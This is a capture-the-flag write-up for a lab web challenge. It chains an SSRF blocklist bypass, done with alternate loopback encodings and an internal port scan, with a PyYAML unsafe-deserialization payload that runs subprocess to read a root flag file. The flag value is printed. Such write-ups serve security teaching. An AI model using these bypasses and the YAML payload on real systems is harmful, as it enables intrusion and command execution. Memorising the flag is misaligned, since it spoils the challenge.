# Cortex ML Platform

## Category
Web — vLAB Operation Chimera, Phase 1: Foothold

## Summary
Chain of two bugs: an SSRF with a naive substring blocklist on the public
app, and an unsafe PyYAML deserialization RCE on an internal-only
"registry" service that the SSRF alone can reach.

## Steps
1. `GET /login` advertises `demo operator: guest / guest`; logging in
   reaches `/dashboard`, which has a "Model Manifest Health Check" form
   hitting `GET /api/fetch?url=<url>`.
2. `/api/fetch` blocks the literal strings `127.0.0.1` / `localhost`
   ("blocked: internal hosts are not permitted") but is a pure substring
   blocklist — bypassed trivially with alternate loopback encodings:
   `0.0.0.0`, `127.1`, decimal `2130706433`, octal `0177.0.0.1`.
3. Port-scanned the app's own host *through* the SSRF (iterating
   `http://127.1:<port>/` for common ports) and found an internal-only
   service on **127.0.0.1:5001** — "cortex-registry: internal service" —
   not reachable from outside the box at all. Its landing page leaks a
   decoy checkpoint token (`vLAB{..._cp_...}`) — a red herring, not the
   real flag.
4. Fuzzed registry paths through the SSRF: `GET /registry/import`
   responds `400 manifest required`; adding `?manifest=<value>` returns
   `imported: <value>`. Sending `manifest=name: test` (YAML) returned
   `imported: {'name': 'test'}` — confirming the registry runs
   `yaml.load()` (not `safe_load`) directly on the manifest string.
5. PyYAML's `!!python/object/apply` tag lets arbitrary Python callables
   run during deserialization. Sent (URL-encoded, inside the SSRF URL's
   `manifest=` query param):
   ```
   !!python/object/apply:subprocess.check_output [['cat','/root/flag.txt']]
   ```
   The registry's response echoed the subprocess output directly:
   `imported: b'vLAB{web-extreme-cortex_bd84cbe58b05}\n'`.
6. Submitted via the portal → **FLAG CAPTURED**.

## Reproduce
```bash
python3 solve.py
# [+] FLAG: vLAB{web-extreme-cortex_bd84cbe58b05}
```

## Flag
vLAB{web-extreme-cortex_bd84cbe58b05}
